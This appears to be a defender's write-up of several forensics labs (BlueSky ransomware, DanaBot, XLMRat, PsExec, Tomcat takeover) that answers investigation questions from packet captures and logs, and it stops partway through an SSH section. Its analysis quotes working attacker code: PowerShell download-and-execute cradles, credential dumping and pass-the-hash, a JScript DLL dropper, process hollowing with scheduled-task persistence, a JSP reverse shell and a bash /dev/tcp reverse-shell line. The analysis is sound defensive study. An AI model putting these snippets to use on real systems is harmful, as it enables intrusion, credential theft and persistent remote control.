# BlueSky Ransomware
![image](https://hackmd.io/_uploads/rkMmmkaIfx.png)
![image](https://hackmd.io/_uploads/B1o9YyjIfl.png)
## Q1 Knowing the source IP of the attack allows security teams to respond to potential threats quickly. Can you identify the source IP responsible for potential port scanning activity?
The evidence for scanning port activity is `RST,ACK` packet because it represents the operating system's automatic response to an unwanted connection attempt on a closed TCP port
![image](https://hackmd.io/_uploads/r1sQNE28fl.png)
The handshark aborted (SYN $\rightarrow$ RST,ACK or SYN $\rightarrow$ SYN-ACK $\rightarrow$ RST) so when the client send SYN request, if the server respond to RST,ACK packet, It can be the evidence for scanning port activity
>87.96.21.84
## Q2 During the investigation, it's essential to determine the account targeted by the attacker. Can you identify the targeted account username?
**The Tabular Data Stream (TDS)** protocol is an application-layer request/response protocol designed specifically to transfer data between client applications and relational database engines
**TCP Handshake $\rightarrow$ TDS Pre-Login $\rightarrow$ TLS Handshake $\rightarrow$ TDS Login7 $\rightarrow$ TDS SQL Batch $\rightarrow$ TDS Response (Data) $\rightarrow$ TCP FIN**:

- **TCP Handshake**:
  - **TCP SYN (Client $\rightarrow$ Server)**: The client sends a request to open a connection to port 1433. 
  - **TCP SYN, ACK (Server $\rightarrow$ Client)**: The server accepts the connection. 
  - **TCP ACK (Client $\rightarrow$ Server)**: Completes the TCP three-way handshake.
- **TDS Pre-Login**:
  - **TDS Pre-Login Request (Type 0x12 | Client $\rightarrow$ Server)**: The client announces the TDS version and instance name, and queries whether the server requires SSL/TLS encryption.
  - **TDS Pre-Login Response (Type 0x04 | Server $\rightarrow$ Client)**: The server acknowledges the parameters and specifies the encryption mode (Encrypt Off / On / Required).
 - **TLS Handshake**:
   - **TLS Client Hello (Client $\rightarrow$ Server)**: Sends a list of supported encryption algorithms.
   -  **TLS Server Hello, Certificate (Server $\rightarrow$ Client**): The server sends a digital certificate to prove its identity. 
   -  **TLS Key Exchange & Cipher Spec**: Both parties exchange symmetric keys and enable encryption for all subsequent packets.
- **TDS Login7**:
  - **TDS7 Login / Login7 (Type 0x10 | Client → Server)**: The client encapsulates the initial information: Username, Password, Host Name, App Name, and Database Name.
  - **TDS Response / Login Response (Type 0x04 | Server → Client)**: 
    - **If login is SUCCESSFUL**: The server returns a token stream containing LOGINACK (Login Acknowledgment) + ENVCHANGE (Switch to the corresponding DB).
    - **If login FAILS**: The server returns an ERROR token (Error Code 18456) and closes the connection.
- **TDS SQL Batch**:
  -  **TDS SQL Batch (Type 0x01 | Client $\rightarrow$ Server)**: Client sends SQL statement as text (eg: SELECT * FROM users;).
  -  **TDS Response (Tabular Data) (Type 0x04 | Server → Client)**: The server executes the statement and returns results comprising: COLMETADATA token (column list/data type format), ROW token (containing data for each record/row), and DONE token (signaling statement completion). (Steps 11 and 12 repeat continuously throughout the session.)

In **TDS7 Login** packet contains credentials information of user so I will check it 
![image](https://hackmd.io/_uploads/SkOtoHhIzg.png)
>username:sa
## Q3 We need to determine if the attacker succeeded in gaining access. Can you provide the correct password discovered by the attacker?
This question can be answered in previous question 
> cyb3rd3f3nd3r$
## Q4 Attackers often change some settings to facilitate lateral movement within a network. What setting did the attacker enable to control the target host further and execute further commands?
In TDS protocol, After Login TDS7 packet, the attacker use this command in SQL batch to enable `xp_cmdshell` to control the target host further and execute further commands 
![image](https://hackmd.io/_uploads/B14WlU3UMe.png)
## Q5 Process injection is often used by attackers to escalate privileges within a system. What process did the attacker inject the C2 into to gain administrative privileges?
This question I take a look in file evtx, In the Windows logging system (especially the Windows Event Log for PowerShell), the HostApplication field is used to record the full path of the process and the parameters/arguments that called and executed that PowerShell command
![image](https://hackmd.io/_uploads/B1NLCT2Ufe.png)
>winlogon.exe 
## Q6 Following privilege escalation, the attacker attempted to download a file. Can you identify the URL of this file downloaded?
I filter GET method packet and sort it by time in Wireshark
![image](https://hackmd.io/_uploads/BJsM1RnIGe.png)
I follow stream of the first packet 
![image](https://hackmd.io/_uploads/rJOY1A3Lzl.png)
the url is http://87.96.21.84 and the file that the attacker download is checking.ps1 so the complete answer is 
> http://87.96.21.84/checking.ps1
## Q7 Understanding which group Security Identifier (SID) the malicious script checks to verify the current user's privileges can provide insights into the attacker's intentions. Can you provide the specific Group SID that is being checked?
the checking.ps1 file has the answer
![image](https://hackmd.io/_uploads/BkgIgR2LGe.png)
## Q8 Windows Defender plays a critical role in defending against cyber threats. If an attacker disables it, the system becomes more vulnerable to further attacks. What are the registry keys used by the attacker to disable Windows Defender functionalities? Provide them in the same order found.
the checking.ps1 file also has the function to disable WindowsDefender
![image](https://hackmd.io/_uploads/SJjYlRhLMl.png)
and the answer is 
![image](https://hackmd.io/_uploads/B16XZ0hUGe.png)
>HKLM:\SOFTWARE\Microsoft\Windows Defender
## Q9 Can you determine the URL of the second file downloaded by the attacker?
this question has the same approach to solve with Q6
>http://87.96.21.84/del.ps1
## Q10 Identifying malicious tasks and understanding how they were used for persistence helps in fortifying defenses against future attacks. What's the full name of the task created by the attacker to maintain persistence?
In checking.ps1 file, there is CleanerEtc function that
[**CleanerEtc function**]

│ 
├──> 1. Download "del.ps1" ──────> Save to C:\ProgramData\del.ps1
│ 
├──> 2. Schedule the Task ──────> Run "del.ps1" for 4 hours under SYSTEM privileges │ (Format: \Microsoft\Windows\MUI\LPupdate)
│ 
└──> 3. Download & IEX ──────────> Execute "ichigo-lite.ps1" directly into RAM
![image](https://hackmd.io/_uploads/rJmFfRnLfl.png)
> the task is created by the attacker is \Microsoft\Windows\MUI\LPupdate
## Q11 Based on your analysis of the second malicious file, What is the MITRE ID of the main tactic the second file tries to accomplish?
First, we need to know what to be executed in second malicious file 
![image](https://hackmd.io/_uploads/rk0BN0hUfg.png)
the command will find and delete old **WMI Event Persistence** links to clean up or reinstall the permission retention mechanism. Iterate through the list of Admin/Administrator tools (such as Task Manager, Process Hacker, Procmon...) and force them to shut down immediately (stop-process-force) so that users cannot detect unusual behavior. According to the **MITRE ATT&CK** framework, this activity falls under the tactic `Defense Evasion`. 
> In MITRE ATT&CK it techniques is TA0005
## Q12 What's the invoked PowerShell script used by the attacker for dumping credentials?
As I already know in Q10, after creating the task, the attacker will execute `ichigo-lite.ps1` file. Then, I check ichigo-lite.ps1 file to see what to be executed
![image](https://hackmd.io/_uploads/H1C2dRhLzl.png)
the command send an HTTP GET request to the C2 Server to retrieve the contents of the extracted_hosts.txt file (a list of the next victim's IP addresses/hostnames on the local network).

```powershell
$hostsContent = Invoke-WebRequest -Uri "http://87.96.21.84/extracted_hosts.txt" | Select-Object -ExpandProperty Content -ErrorAction Stop
```
Call the `Invoke-PowerDump` function to read the Registry **SAM + SYSTEM**, extract all NTLM hashes of local accounts, and save them to the file **C:\ProgramData\hashes.txt**.  so the answer for this question is `Invoke-PowerDump.ps1`
```powershell=
$EncodedCommand = "KE5ldy1PYmplY3QgU3lzdGVtLk5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vODcuOTYuMjEuODQvSW52b2tlLVBvd2VyRHVtcC5wczEnKSB8IEludm9rZS1FeHByZXNzaW9uDQoNCg=="
Invoke-Expression -Command ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($EncodedCommand)))
$EncodedCommand. The string after decoding is: 
(New-Object System.Net.WebClient).DownloadString('[http://87.96.21.84/Invoke-PowerDump.ps1](http://87.96.21.84/Invoke-PowerDump.ps1)') | Invoke-Expression
$EncodedExec = "SW52b2tlLVBvd2VyRHVtcCA|+IE91dC1GaWxlIC1GaWxlUGF0aCAiQzpcUHJvZ3JhbURhdGFcaGFzaGVzLnR4dCI="
Invoke-Expression -Command ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($EncodedExec)))
The string $EncodedExec, when decoded, will be:
Invoke-PowerDump | Out-File -FilePath "C:\ProgramData\hashes.txt"
```

Processing and extracting **NTLM hash(Username:RID:LM-Hash:NTLM-Hash:::)**
```powershell
$usernames = @()
$passwordHashes = @()$hashesContent = Get-Content -Path "C:\ProgramData\hashes.txt" -ErrorAction SilentlyContinue

if ($hashesContent) {
    foreach ($line in $hashesContent) {$pattern =  "^(.*?):\d+:(.*?):(.*?):.*?:"

        if ($line -match$pattern) {
            $username =$matches[1].Trim()
            $passwordHash =$matches[3].Trim()
            $usernames +=$username
            $passwordHashes +=$passwordHash
        }
    }
}
```
Pass-the-Hash, Lateral Movement
```powershell
if ($usernames.Count -gt 0 -and$passwordHashes.Count -gt 0) {
    if ($hostsContent) {
        foreach ($targetHost in$hostsContent -split "`n") {
            if (![string]::IsNullOrWhiteSpace($targetHost)) {
                $username = $usernames[0]
                $password = $passwordHashes[0]
                Invoke-SMBExec -Target $targetHost -Username $username -Hash $password
            }
        }
    } 
}
```
Drop Secondary Payload
```powershell
Function Download-FileFromURL {
    param (
        [string]$url,
        [string]$destinationPath
    )

    try {
        $webClient = New-Object System.Net.WebClient
        $webClient.DownloadFile($url, $destinationPath)
        Write-Host "File downloaded from $url to $destinationPath"
        return $true
    } catch {
        Write-Host "Error downloading file from $url"
        return $false
    }
}

$blueUri = "http://87.96.21.84/javaw.exe"
$downloadDestination = "C:\ProgramData\javaw.exe"

$downloadSuccess = Download-FileFromURL -url $blueUri -destinationPath $downloadDestination

if ($downloadSuccess) {
    # Start-Process -FilePath $downloadDestination -ArgumentList "/silent" -NoNewWindow -Wait
}
```
## Q13 Understanding which credentials have been compromised is essential for assessing the extent of the data breach. What's the name of the saved text file containing the dumped credentials?
In previous question, I can find the answer 
> hashes.txt
## Q14 Knowing the hosts targeted during the attacker's reconnaissance phase, the security team can prioritize their remediation efforts on these specific hosts. What's the name of the text file containing the discovered hosts?
In the first step of previous question, I can find the answer for this question
> extracted_hosts.txt
## Q15 After hash dumping, the attacker attempted to deploy ransomware on the compromised host, spreading it to the rest of the network through previous lateral movement activities using SMB. You’re provided with the ransomware sample for further analysis. By performing behavioral analysis, what’s the name of the ransom note file?
In the last step, the attacker downloads javaw.exe from 87.96.21.84 which is the server control (C2 server) that the attacker used to receive C2 / TDS SQL Server connections so the malicious execute file is javaw.exe
![image](https://hackmd.io/_uploads/Sk7pxyTIze.png)
I copy the hash of this file and paste it in virustotal 
![image](https://hackmd.io/_uploads/HJ3xW168zx.png)
the answer for this question is the behavior of this malware
![image](https://hackmd.io/_uploads/H1lLWJ6Lfx.png)
## Q16 In some cases, decryption tools are available for specific ransomware families. Identifying the family name can lead to a potential decryption solution. What's the name of this ransomware family?
![image](https://hackmd.io/_uploads/rkvsbJTLfg.png)
>bluesky
# DanaBot Lab
![image](https://hackmd.io/_uploads/H1c4Sy6LMe.png)
## Q1 Which IP address was used by the attacker during the initial access?
I check GET method of http and found request for login.php
![image](https://hackmd.io/_uploads/B1jJ9yTIGl.png)
but instead of normally login.php file, the response packet returns obfucated code so this stream can tell me the IP address of the attacker used 
> 62.173.142.148
## Q2 What is the name of the malicious file used for initial access?
![image](https://hackmd.io/_uploads/HJDj9yaLfg.png)
## Q3 What is the SHA-256 hash of the malicious file used for initial access?
I export the file and count its sha256 hash
![image](https://hackmd.io/_uploads/BJ_Ei16LGg.png)
## Q4 Which process was used to execute the malicious file?
I search on the internet
![image](https://hackmd.io/_uploads/rJFj21aLfx.png)
![image](https://hackmd.io/_uploads/B1-z21T8ze.png)
moreover, in malicious file, I can see that
![image](https://hackmd.io/_uploads/rJu1h1aLGe.png)
>WScript.exe
## Q5 What is the file extension of the second malicious file utilized by the attacker?
In this question I will deobfucate the obfucated file in the previous question by using npx webcrack
![image](https://hackmd.io/_uploads/S1jkgea8zg.png)
After deobfucating it, I have this file
![image](https://hackmd.io/_uploads/HJNbxlpLfe.png)

This function accepts a length parameter, `_0x5c5160`, to generate a random string with a `.dll` extension.
```javascript
function _0x414360(_0x5c5160) {
  var _0x119065 = "";
  var _0x4f008b = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
  var _0x5a393f = _0x4f008b.length;
  for (var _0x3d45b7 = 0; _0x3d45b7 < _0x5c5160; _0x3d45b7++) {
    _0x119065 += _0x4f008b.charAt(Math.floor(Math.random() * _0x5a393f));
  }
  return _0x119065 + ".dll";
}
```
**_0x23d4f8**: URL path to server C2 to download the malicious DLL file.

**_0x48a85a** = **_0x414360(10)**: Calls a function to generate a random filename consisting of 10 characters (Example: XyZpQrsTuv.dll).

**Get SpecialFolder(2):** Get path to the temporary folder of the Windows system (usually C:\Users\<Username>\AppData\Local\Temp).

The value 2 represents TemporaryFolder.

_0x44bdd9: The full path will be: C:\Users\<Username>\AppData\Local\Temp\XyZpQrsTuv.dll.
```javascript
var _0x23d4f8 = "http://soundata.top/resources.dll";
var _0x48a85a = _0x414360(10);
var _0x44bdd9 = new ActiveXObject("Scripting.FileSystemObject").GetSpecialFolder(2) + "\\" + _0x48a85a;
```
**WScript.CreateObject("MSXML2.XMLHTTP")**: Initialize the HTTP client object of the Windows Script Host.
**.Open("GET", _0x23d4f8, false)**: Open a synchronous HTTP GET connection (false means wait for the load to finish before proceeding to the next line).

**.Send()**:Send a request to download the resources.dll file from the URL http://soundata.top/resources.dll.
```javascript 
var _0x5da57f = WScript.CreateObject("MSXML2.XMLHTTP");
_0x5da57f.Open("GET", _0x23d4f8, false);
_0x5da57f.Send();
```

Write binary files to the hard drive.
``` javascript
if (_0x5da57f.Status == 200) {
  var _0x3c8952 = WScript.CreateObject("ADODB.Stream");
  _0x3c8952.Open();
  _0x3c8952.Type = 1;
  _0x3c8952.Write(_0x5da57f.ResponseBody);
  _0x3c8952.Position = 0;
  _0x3c8952.SaveToFile(_0x44bdd9, 2);
  _0x3c8952.Close();
  ...
}
```

Executing malicious DLL code
``` javacript
var _0x1e16b0 = WScript.CreateObject("Wscript.Shell");
  _0x1e16b0.Run("rundll32.exe /B " + _0x44bdd9 + ",start", 0, true);
```
so the file downloaded is resource.dll
> dll
## Q6 What is the MD5 hash of the second malicious file?
I count md5sum of that file 
![image](https://hackmd.io/_uploads/BkCmQgTLMe.png)
>e758e07113016aca55d9eda2b0ffeebe

# XLMRat
![image](https://hackmd.io/_uploads/Hk6EBnpIzl.png)
## Q1 The attacker successfully executed a command to download the first stage of the malware. What is the URL from which the first malware stage was installed?
First, I filter GET method packet in http
![image](https://hackmd.io/_uploads/BJaZdhpLGe.png)
I follow stream of the first packet, there is malicious code in this packet
![image](https://hackmd.io/_uploads/rJp0AR68Gg.png)
![image](https://hackmd.io/_uploads/HypeJ1C8Gx.png)
Then, I write a code to combine this code in 1 strings 
![image](https://hackmd.io/_uploads/Hy5kZkRIMg.png)
after running the code, the strings is Powershell command
![image](https://hackmd.io/_uploads/Hkpx-kAIGl.png)
```powershell
[BYTe[]];$A123='IeX(NeW-OBJeCT NeT.W';$B456='eBCLIeNT).DOWNLO';[BYTe[]];$C789='VAN(''http://45.126.209.4:222/mdm.jpg'')'.RePLACe('VAN','ADSTRING');[BYTe[]];IeX($A123+$B456+$C789)WScript.ShellCmd.exe /c POWeRSHeLL.eXe -NOP -WIND HIDDeN -eXeC BYPASS -NONI
```
When the three variables are concatenated, the statement is completed
``` powershell
IeX(NeW-OBJeCT NeT.WeBCLIeNT).DOWNLOADSTRING('[http://45.126.209.4:222/mdm.jpg](http://45.126.209.4:222/mdm.jpg)')
```
this command will permit the script downloaded to run directly
> http://45.126.209.4:222/mdm.jpg
## Q2 Which hosting provider owns the associated IP address?
I check it on hostingchecker.com website
![image](https://hackmd.io/_uploads/SkR_Q10Uze.png)
## Q3 By analyzing the malicious scripts, two payloads were identified: a loader and a secondary executable. What is the SHA256 of the malware executable?
I use cyberchef to decrypt the hex strings in file mdm.jpg
![image](https://hackmd.io/_uploads/Bye7VkRIfx.png)
It's a windows Portable Executable file 
![image](https://hackmd.io/_uploads/SJ-XU1R8Gx.png)
I count sha256 hash of that file 
![image](https://hackmd.io/_uploads/By_b8J0Lzx.png)
> 1eb7b02e18f67420f42b1d94e74f3b6289d92672a0fb1786c30c03d68e81d798
## Q4 What is the malware family label based on Alibaba?
I submit it on Virustotal
![image](https://hackmd.io/_uploads/Bk7w8JRUze.png)
## Q5 What is the PE header compile (Creation Time) timestamp of the malware?
![image](https://hackmd.io/_uploads/ByM3U1CIMg.png)
> 2023-10-30 15:08
## Q6 Which LOLBin is leveraged for stealthy process execution in this script? Provide the full path.
**LOLBin** are legitimate executable files that are built-in in an operating system (such as Windows or Linux) but are exploited by attackers to carry out malicious activities
I extract the script in the same packet
![image](https://hackmd.io/_uploads/SkW4O1RIGg.png)
I deobfucate this script by replace "#" with ""
![image](https://hackmd.io/_uploads/HJG8OJ0UMx.png)
and LOLBin leveraged for stealthy process execution in this script
![image](https://hackmd.io/_uploads/SkFdukCUMx.png)
> C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegSvcs.exe
## Q7 The script is designed to drop several files. List the names of the files dropped by the script.
> Conted.ps1,Conted.bat,Conted.vbs

**Data conversion**: Split the hex strings `$hexString_bbb` and `$hexString_pe` into raw byte arrays (`$NKbb and $pe`).
**Remove obfuscated characters**: Use the -replace '#', '' property to restore obfuscated keywords such as Load, NewPE2.PE, Execute, Invoke.
**Direct loading into RAM**: [Reflection.Assembly]::Load($pe) loads the malicious executable/DLL directly into RAM without saving it to the hard drive.
**Injection target**: C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegSvcs.exe (a standard Windows system tool/LOLBin).

**Stealth execution**: Calls the Execute method from the loaded DLL to launch RegSvcs.exe, emptying the process's memory and injecting malicious code ($NKbb) inside. This technique allows the illegal behavior to hide behind a trusted system process to bypass Antivirus/EDR.

```powershell

Sleep 5
[Byte[]] $NKbb = $hexString_bbb -split '_' | ForEach-Object { [byte]([convert]::ToInt32($_, 16)) }
[Byte[]] $pe = $hexString_pe -split '_' | ForEach-Object { [byte]([convert]::ToInt32($_, 16)) }

Sleep 5
$HM = 'L###############o################a#d' -replace '#', ''
$Fu = [Reflection.Assembly]::$HM($pe)


$NK = $Fu.GetType('N#ew#PE#2.P#E'-replace  '#', '')
$MZ = $NK.GetMethod('Execute')
$NA = 'C:\W#######indow############s\Mi####cr'-replace  '#', ''
$AC = $NA + 'osof#####t.NET\Fra###mework\v4.0.303###19\R##egSvc#####s.exe'-replace  '#', ''
$VA = @($AC, $NKbb)

$CM = 'In#################vo################ke'-replace '#', ''
$EY = $MZ.$CM($null, [object[]] $VA)
```
The code creates 3 continuous files in the C:\Users\Public\ folder:
- **Conted.ps1**: Contains the entire PowerShell code that performs Process Hollowing mentioned above.
- **Conted.bat**: Call PowerShell to run Conted.ps1 in hidden mode (-WindowStyle Hidden -ExecutionPolicy Bypass).
- **Conted.vbs**: Run the Conted.bat file with the visibility flag = 0 to completely eliminate the black window (CMD) appearing on the screen.

```powershell
'@
[IO.File]::WriteAllText("C:\Users\Public\Conted.ps1", $Content)


$Content = @'
@e%Conted%%Conted% off
set "ps=powershell.exe"
set "Contedms=-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass"
set "cmd=C:\Users\Public\Conted.ps1"
%ps% %Contedms% -Command "& '%cmd%'"
exit /b

'@
[IO.File]::WriteAllText("C:\Users\Public\Conted.bat", $Content)

$Content = @'
on error resume next
Function CreateWshShellObj()
    Dim objName
    objName = "WScript.Shell"
    Set CreateWshShellObj = CreateObject(objName)
End Function

Function GetFilePath()
    Dim filePath
    filePath = "C:\Users\Public\Conted.bat"
    GetFilePath = filePath
End Function

Function GetVisibilitySetting()
    Dim visibility
    visibility = 0
    GetVisibilitySetting = visibility
End Function

Function RunFile(wshShellObj, filePath, visibility)
    wshShellObj.Run filePath, visibility
End Function

Set wshShellObj = CreateWshShellObj()
filePath = GetFilePath()
visibility = GetVisibilitySetting()
Call RunFile(wshShellObj, filePath, visibility)

'@
[IO.File]::WriteAllText("C:\Users\Public\Conted.vbs", $Content)
```
Initialize a Scheduled Task to maintain its background (Persistence):
- **Use the COM Object Schedule.Service** to interact directly with Windows Task Scheduler.
- **Fake task name**: Name the task `Update Edge` to impersonate a legitimate browser update process.
- **Run frequency**: Schedule (PT2M) the Conted.vbs file to be triggered every 2 minutes, ensuring the malware automatically restarts continuously even if stopped.
``` powershell
Sleep 2

$scheduler = New-Object -ComObject Schedule.Service
$scheduler.Connect()

$taskDefinition = $scheduler.NewTask(0)
$taskDefinition.RegistrationInfo.Description = "Runs a script every 2 minutes"
$taskDefinition.Settings.Enabled = $true
$taskDefinition.Settings.DisallowStartIfOnBatteries = $false

$trigger = $taskDefinition.Triggers.Create(1)  # 1 = TimeTrigger
$trigger.StartBoundary = [DateTime]::Now.ToString("yyyy-MM-ddTHH:mm:ss")
$trigger.Repetition.Interval = "PT2M"

# .......... ...... Action
$action = $taskDefinition.Actions.Create(0)  # 0 = ExecAction
$action.Path = "C:\Users\Public\Conted.vbs"

$taskFolder = $scheduler.GetFolder("\")
$taskFolder.RegisterTaskDefinition("Update Edge", $taskDefinition, 6, $null, $null, 3)       
```
Moreover,
`$hexString_pe` — Malware Injector/Loader DLL: A compiled .NET library/source code file (containing the NewPE2.PE class).
- **Function**: Contains engineering algorithms (Execute functions) to perform Process Hollowing. It is loaded directly into PowerShell via [Reflection.Assembly]::Load() to act as a control "tool".

`$hexString_bbb` — Main Payload / Final Executable: This is the attacker's main executable file (e.g., RAT, Spyware, Trojan, Infostealer...).
- **Function**: This is just raw data (raw payload). It doesn't run itself but is passed as a parameter (`$NKbb`) to the Injector's Execute function (`$hexString_pe`), after which the Injector injects all this data into the RegSvcs.exe process's memory.
# PsExec Hunt Lab
**PsExec** is a legitimate Microsoft Sysinternals tool used for remote administration, but it is often abused by attackers for lateral movement.
![image](https://hackmd.io/_uploads/ryeOYNgRLze.png)
When PsExec is executed to connect to a remote machine, the network-level process unfolds in five key steps: 
- 1. **NTLM/SMB Authentication (Port 445)**: The attacking machine establishes an SMB2 connection and authenticates using a Domain or Local Admin account.
- 2. **Opening the Administrative Share `(ADMIN$)`**: The attacker connects to the hidden network share `\\<Target_IP>\ADMIN$`. 
- 3. **Uploading the Service File (PSEXESVC.exe)**: The PSEXESVC.exe service executable is copied from the attacker's machine to the victim's `C:\Windows\` directory via the `ADMIN$` share. 
- 4. **Opening the Communication Share `(IPC$)`**: The attacker connects to `\\<Target_IP>\IPC$` and interacts with the Named Pipe `\PIPE\svcctl (Service Control Manager)` to register and launch the `PSEXESVC` service. 
- 5. **Command Control and Execution**: The PSEXESVC service runs with `NT AUTHORITY\SYSTEM` privileges on the victim's machine, creating random Named Pipes over `IPC$` to transmit command data (stdin/stdout/stderr).
## Q1 To effectively trace the attacker's activities within our network, can you identify the IP address of the machine from which the attacker initially gained access?
There is a high-volumn traffic between 10.0.0.130 and 10.0.0.133
![image](https://hackmd.io/_uploads/rk_qreR8Gx.png)
the request is sent by `10.0.0.130` so I think it's the attacker's IP address
![image](https://hackmd.io/_uploads/r1G2tMAUGx.png)
## Q2 To fully understand the extent of the breach, can you determine the machine's hostname to which the attacker first pivoted?
I filter the attacker's IP address and sort the packet by time
![image](https://hackmd.io/_uploads/HkKr9GR8Gl.png)
In the packet SMB2 Sessions Setup Response has the answer
![image](https://hackmd.io/_uploads/HJsdqzRUGx.png)
> SALES-PC
## Q3 Knowing the username of the account the attacker used for authentication will give us insights into the extent of the breach. What is the username utilized by the attacker for authentication?
In NTLMSSP_AUTH packet of smb2 protocol contains the username of the account the attacker used for authentication
![image](https://hackmd.io/_uploads/SyJwifALGe.png)
>ssales
## Q4 After figuring out how the attacker moved within our network, we need to know what they did on the target machine. What's the name of the service executable the attacker set up on the target?
In SMB traffic, the attacker request for the file PSEXESVC.exe
![image](https://hackmd.io/_uploads/r1qJnM0IGx.png)
## Q5 We need to know how the attacker installed the service on the compromised machine to understand the attacker's lateral movement tactics. This can help identify other affected systems. Which network share was used by PsExec to install the service on the target machine?
![image](https://hackmd.io/_uploads/Bysk6zAIGe.png)
>ADMIN$
## Q6 We must identify the network share used to communicate between the two machines. Which network share did PsExec use for communication?
>IPC$
## Q7 Now that we have a clearer picture of the attacker's activities on the compromised machine, it's important to identify any further lateral movement. What is the hostname of the second machine the attacker targeted to pivot within our network?
In NTLMSSP_challenge packet of SMB2 protocol will contains this 
![image](https://hackmd.io/_uploads/ryknpMRLGe.png)
# Tomcat Takeover Lab
![image](https://hackmd.io/_uploads/HJ3HH5R8fg.png)
## Q1 Given the suspicious activity detected on the web server, the PCAP file reveals a series of requests across various ports, indicating potential scanning behavior. Can you identify the source IP address responsible for initiating these requests on our server?
I filter `tcp.flags.syn==1 && tcp.flags.ack==0` in Wireshark to discover requests sent by the attacker to indicate potential scanning behaviour
![image](https://hackmd.io/_uploads/SyPk85R8Ge.png)
>14.0.0.120
## Q2  Based on the identified IP address associated with the attacker, can you identify the country from which the attacker's activities originated?
I check it on [this website](https://whatismyipaddress.com/)
![image](https://hackmd.io/_uploads/Hkbt85ALfg.png)
## Q3 From the PCAP file, multiple open ports were detected as a result of the attacker's active scan. Which of these ports provides access to the web server admin panel?
I filter the IP address of the attacker and http protocol in Wireshark. It will demonstrate the port provided to access to web server admin panel
![image](https://hackmd.io/_uploads/rywuv9A8zg.png)
>8080
## Q4 Following the discovery of open ports on our server, it appears that the attacker attempted to enumerate and uncover directories and files on our web server. Which tools can you identify from the analysis that assisted the attacker in this enumeration process? 
When an attacker performs a brute-force scan for hidden files and directories, they use automated tools to send thousands of requests for potential paths. Since the majority of the guessed paths do not actually exist on the server, the web server will generate a large number of HTTP 404 Not Found responses in the access logs or packet capture (PCAP) data. 
![image](https://hackmd.io/_uploads/BkBsKcA8Mx.png)
I follow stream of 1 packet in there and discover the tool is 
![image](https://hackmd.io/_uploads/rJDAKcALfl.png)
>gobuster
## Q5 After the effort to enumerate directories on our web server, the attacker made numerous requests to identify administrative interfaces. Which specific directory related to the admin panel did the attacker uncover?
**HTTP 200 OK (Successful attempt)**: When a request targets an actual directory on the server (e.g., /administrator or /admin_panel), the server accepts the request and returns the page content along with the 200 OK status code. I filter the response code 200 in Wireshark
![image](https://hackmd.io/_uploads/H1EuocR8Gg.png)
Then I check Request URI to find directory related to the admin panel
![image](https://hackmd.io/_uploads/S1gss90Uzx.png)
>/manager
## Q6 After accessing the admin panel, the attacker tried to brute-force the login credentials. Can you determine the correct username and password that the attacker successfully used for login?
The HTTP POST method is used to transmit data from a login form to the server; consequently, all account and password information entered by a user or an attacker is encapsulated within the request body of these packets.
![image](https://hackmd.io/_uploads/rkl825CUMg.png)
>admin:tomcat
## Q7 Once inside the admin panel, the attacker attempted to upload a file with the intent of establishing a reverse shell. Can you identify the name of this malicious file from the captured data?
I follow the POST method packet in previous question and find the filename of malicious file
![image](https://hackmd.io/_uploads/HkuVp50LMl.png)
## Q8 After successfully establishing a reverse shell on our server, the attacker aimed to ensure persistence on the compromised machine. From the analysis, can you determine the specific command they are scheduled to run to maintain their presence?
I extract the file from POST method packet
![image](https://hackmd.io/_uploads/HkXEA5RUzl.png)
I inflate the file
![image](https://hackmd.io/_uploads/ry4qC5CUfe.png)
This is a typical JSP reverse shell code snippet used to hijack a server running Java applications
```
<%@page import="java.lang.*"%>
<%@page import="java.util.*"%>
<%@page import="java.io.*"%>
<%@page import="java.net.*"%>

<%
  class StreamConnector extends Thread
  {
    InputStream ns;
    OutputStream vA;

    StreamConnector( InputStream ns, OutputStream vA )
    {
      this.ns = ns;
      this.vA = vA;
    }

    public void run()
    {
      BufferedReader w7  = null;
      BufferedWriter kLz = null;
      try
      {
        w7  = new BufferedReader( new InputStreamReader( this.ns ) );
        kLz = new BufferedWriter( new OutputStreamWriter( this.vA ) );
        char buffer[] = new char[8192];
        int length;
        while( ( length = w7.read( buffer, 0, buffer.length ) ) > 0 )
        {
          kLz.write( buffer, 0, length );
          kLz.flush();
        }
      } catch( Exception e ){}
      try
      {
        if( w7 != null )
          w7.close();
        if( kLz != null )
          kLz.close();
      } catch( Exception e ){}
    }
  }

  try
  {
    String ShellPath;
if (System.getProperty("os.name").toLowerCase().indexOf("windows") == -1) {
  ShellPath = new String("/bin/sh");
} else {
  ShellPath = new String("cmd.exe");
}

    Socket socket = new Socket( "10.0.0.142", 80 );
    Process process = Runtime.getRuntime().exec( ShellPath );
    ( new StreamConnector( process.getInputStream(), socket.getOutputStream() ) ).start();
    ( new StreamConnector( socket.getInputStream(), process.getOutputStream() ) ).start();
  } catch( Exception e ) {}
%>
```
The victim's machine automatically initiates a call back to the attacker's machine at IP 10.0.0.142 via port 80.
```
Socket socket = new Socket( "10.0.0.142", 80 );
```
I filter this port in Wireshark
![image](https://hackmd.io/_uploads/SJOVWjRIGl.png)
Then, I follow the stream
![image](https://hackmd.io/_uploads/r1G8ZsRLGe.png)
>/bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'
# EscapeRoom Lab
## sshv2 protocol
**Protocol Exchange $\rightarrow$ Key Exchange Init $\rightarrow$ Diffie-Hellman Group Exchange Request $\rightarrow$ Diffie-Hellman Group Exchange Group $\rightarrow$ Diffie-Hellman Group Exchange Init $\rightarrow$ Diffie-Hellman Group Exchange Reply, New Keys $\rightarrow$ New Keys $\rightarrow$ Encrypted Packets**
- 1. **Protocol Exchange**: 
  -  **(Server $\rightarrow$ Client)**: The server sends the SSH-2.0-OpenSSH_5.9p1 Debian-5ubuntu1 version information string
  -  **(Client $\rightarrow$ Server)**: The client sends back its SSH-2.0-OpenSSH_5.0 version information.
- 2. **Key Exchange Init**: Both the Server and the Client send a Key Exchange Init packet containing a list of encryption algorithms, hashing algorithms (MAC), and KEX methods that each party supports to conduct the agreement.
- 3. **Diffie-Hellman Group Exchange Request**: The client requests the server to suggest suitable mathematical parameters (Diffie-Hellman groups) for key exchange.
- 4. **Diffie-Hellman Group Exchange Group**: The server responds with the Diffie-Hellman group parameters selected for the client.
